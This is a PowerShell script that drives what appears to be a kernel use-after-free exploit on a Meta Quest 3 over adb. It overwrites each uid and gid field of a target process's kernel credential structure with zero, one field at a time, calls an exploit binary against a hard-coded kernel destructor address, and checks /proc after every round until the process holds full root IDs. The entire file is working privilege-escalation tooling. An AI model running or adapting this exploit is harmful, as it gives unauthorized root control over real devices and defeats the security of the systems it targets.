param(
  [Parameter(Mandatory = $true)][string]$CredHex,
  [Parameter(Mandatory = $true)][int]$HolderPid,
  [int]$OuterRounds = 6,
  [int]$RunsPerRound = 5,
  [string]$Destructor = '0xffffffe85be400c0',
  [switch]$NoRelease
)
$ErrorActionPreference = 'Continue'
$A = 'C:\Android\adb.exe'
$dev = $env:ANDROID_SERIAL
if (-not $dev) { throw 'Set ANDROID_SERIAL to the Quest 3 serial' }
$loop = Join-Path $PSScriptRoot 'loop_run1.ps1'
$destructor = $Destructor
$marker = '/data/local/tmp/bingsu_go'

$cred = [Convert]::ToUInt64($CredHex, 16)
$boot0 = (& $A -s $dev shell 'cat /proc/sys/kernel/random/boot_id' 2>&1 | Out-String).Trim()
Write-Host "BOOT $boot0 cred=0x$('{0:x}' -f $cred) pid=$HolderPid"

function Get-Ids {
  $raw = (& $A -s $dev shell "cat /proc/$HolderPid/status" 2>&1 | Out-String)
  if ($raw -notmatch 'Uid:\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)') { return $null }
  $u = @($Matches[1], $Matches[2], $Matches[3], $Matches[4] | ForEach-Object { [int]$_ })
  if ($raw -notmatch 'Gid:\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)') { return $null }
  $g = @($Matches[1], $Matches[2], $Matches[3], $Matches[4] | ForEach-Object { [int]$_ })
  return [pscustomobject]@{ U = $u; G = $g }
}

function Field-Value($ids, $kind, $idx) {
  if ($null -eq $ids) { return -1 }
  if ($kind -eq 'Uid') { return $ids.U[$idx] }
  return $ids.G[$idx]
}

# Include uid so a fresh holder can be zeroed end-to-end.  If a prior
# single-field run already zeroed it, the SKIP path handles that.
$fields = @(
  @{ Name = 'uid';   Off = 4;  Kind = 'Uid'; Idx = 0 },
  @{ Name = 'gid';   Off = 8;  Kind = 'Gid'; Idx = 0 },
  @{ Name = 'suid';  Off = 12; Kind = 'Uid'; Idx = 2 },
  @{ Name = 'sgid';  Off = 16; Kind = 'Gid'; Idx = 2 },
  @{ Name = 'euid';  Off = 20; Kind = 'Uid'; Idx = 1 },
  @{ Name = 'egid';  Off = 24; Kind = 'Gid'; Idx = 1 },
  @{ Name = 'fsuid'; Off = 28; Kind = 'Uid'; Idx = 3 },
  @{ Name = 'fsgid'; Off = 32; Kind = 'Gid'; Idx = 3 }
)

foreach ($f in $fields) {
  $addr = '0x{0:x}' -f ($cred + [uint64]$f.Off)
  $ids = Get-Ids
  $v = Field-Value $ids $f.Kind $f.Idx
  if ($v -eq 0) { Write-Host "SKIP $($f.Name) already 0"; continue }
  Write-Host "FIELD $($f.Name) off=$($f.Off) addr=$addr current=$v"

  $done = $false
  for ($r = 1; $r -le $OuterRounds -and -not $done; $r++) {
    $bootNow = (& $A -s $dev shell 'cat /proc/sys/kernel/random/boot_id' 2>&1 | Out-String).Trim()
    if ($bootNow -ne $boot0) { Write-Host "BOOT_CHANGED $bootNow"; exit 2 }
    $tag = "bz_$($f.Name)_$r"
    Write-Host "ROUND $tag target=$addr"
    $out = & powershell -NoProfile -ExecutionPolicy Bypass -File $loop -Count $RunsPerRound -Base 380000 -TagPrefix $tag -Target $addr -Value 2000 -Destructor $destructor -Users 1 -Bin uar_exp_m16 2>&1 | Out-String
    ($out -split "`r?`n" | Where-Object { $_ -match '^\[' -or $_ -match 'OUTCOME|STOP' }) | ForEach-Object { Write-Host "  $_" }
    if ($out -match 'OUTCOME REBOOT') { Write-Host 'ABORT reboot'; exit 3 }
    if ($out -match 'OUTCOME ADB_LOST') { Write-Host 'ABORT adb lost'; exit 4 }
    Start-Sleep -Milliseconds 800
    $ids = Get-Ids
    $v = Field-Value $ids $f.Kind $f.Idx
    Write-Host "  verify $($f.Name)=$v ids=$($ids.U -join '/') gid=$($ids.G -join '/')"
    if ($v -eq 0) { $done = $true }
  }
  if (-not $done) { Write-Host "FAILED $($f.Name)"; exit 5 }
}

$ids = Get-Ids
Write-Host "FINAL uid=$($ids.U -join '/') gid=$($ids.G -join '/')"
if (($ids.U -join ',') -ne '0,0,0,0' -or ($ids.G -join ',') -ne '0,0,0,0') {
  Write-Host 'FINAL_NOT_ZERO'; exit 6
}

if ($NoRelease) {
  Write-Host 'ALL_EIGHT_ZERO - release suppressed (caps stage next)'
  exit 0
}

Write-Host 'ALL_EIGHT_ZERO - releasing holder'
& $A -s $dev shell "touch $marker" 2>&1 | Out-Null
Start-Sleep -Seconds 2
& $A -s $dev shell 'cat /data/local/tmp/bingsu_hold.log' 2>&1
